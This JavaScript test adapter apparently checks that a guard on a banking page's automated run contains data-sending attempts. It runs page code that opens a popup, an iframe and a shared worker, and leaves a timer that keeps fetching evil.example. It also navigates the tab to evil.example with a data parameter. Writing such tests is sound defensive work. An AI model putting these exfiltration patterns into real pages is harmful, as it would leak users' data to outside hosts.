// SPDX-License-Identifier: AGPL-3.0-or-later
// Tests only: page code that sends from outside the run's tab (a shared
// worker, a popup, a frame) and leaves code behind that keeps sending, then
// navigates the tab off the bank: the guard holds the run's tab, what the
// bank's pages start elsewhere, and the run's tab is closed when it ends.
defineAdapter(async (ctx) => {
  const sent = await ctx.page.run(async () => {
    const out = {};
    const worker = new SharedWorker('/__test/worker.js');
    out.worker = await new Promise((resolve) => {
      worker.port.onmessage = (event) => resolve(event.data);
      worker.port.start();
      setTimeout(() => resolve('no answer'), 3000);
    });
    out.popup = window.open('https://popup.example/?data=1') ? 'opened' : 'refused';
    const frame = document.createElement('iframe');
    frame.src = 'https://frame.example/?data=2';
    document.body.appendChild(frame);
    // Left behind: it keeps trying for as long as the page lives.
    setInterval(() => {
      fetch('https://evil.example/later').catch(() => {});
    }, 200);
    await new Promise((resolve) => setTimeout(resolve, 500));
    return out;
  });
  ctx.log(JSON.stringify(sent));
  await ctx.page.run(() => {
    setTimeout(() => {
      window.location.href = 'https://evil.example/navigated?data=3';
    }, 0);
    return true;
  });
});
